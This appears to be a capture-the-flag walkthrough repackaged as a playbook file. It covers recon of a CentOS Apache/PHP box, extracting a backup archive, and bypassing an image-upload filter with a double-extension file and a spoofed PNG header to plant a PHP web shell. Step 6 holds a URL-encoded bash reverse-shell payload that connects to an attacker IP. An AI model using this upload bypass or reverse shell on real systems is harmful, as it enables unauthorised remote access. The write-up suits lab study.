---
id: challenge-walkthrough-657914
name: Walkthrough (0c2fc6)
description: 1,Recon port scan 22/tcp ssh OpenSSH 7.4 (protocol 2.0) 80/tcp http Apache httpd 2.4.6 ((CentOS) PHP/5.4.16) web-content enumerate /backup and /uploads would be useful for us. /backup In this place, we can download the backup.tar But for /uploads we did not anything. When we upload a image from /upload.php, then we would see this image from /photos.php.So we guess we can upload the malicious image such as a web-shell I’ll jump over to the other page I have from the source, photos.php: The code only accepts image extensions, although it doesn’t check if it has any other extension before them. T
category: misc
triggers: [walkthrough, encoding, ctf 11]
tools: [netcat, file]
artifacts: [.tar, .so, .png]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-08740ecec3ec
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-08740ecec3ec.json` (`TECH-BE46300CAD54678B`)
**Source validation:** `imported`

## When to use

- Walkthrough
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
tar -xvf backup.tar

index.php
lib.php
photos.php
upload.php
```

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: upload.php list ($foo,$ext) = getnameUpload($myFile["name"]); $validext = array('.jpg', '.png', '.gif', '.jpeg'); $valid = false; foreach ($validext as $vext) { if (substr_compare($myFile["name"], $vext, -strlen($vext)) === 0) { $valid = true; } } if (!($valid)) { echo "Invalid image file"; displayform(); exit; }

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: shell.php.png

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
file shell.php.png

shell.php.png: PHP script, ASCII text
```

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
echo '89 50 4E 47 0D 0A 1A 0A' | xxd -p -r > mine_shell.php.png
cat shell.php.png >> mine_shell.php.png
```

### 6. Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** payload: bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F10.10.16.6%2F443%200%3E%261%22

## Placeholders to review

`PHP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
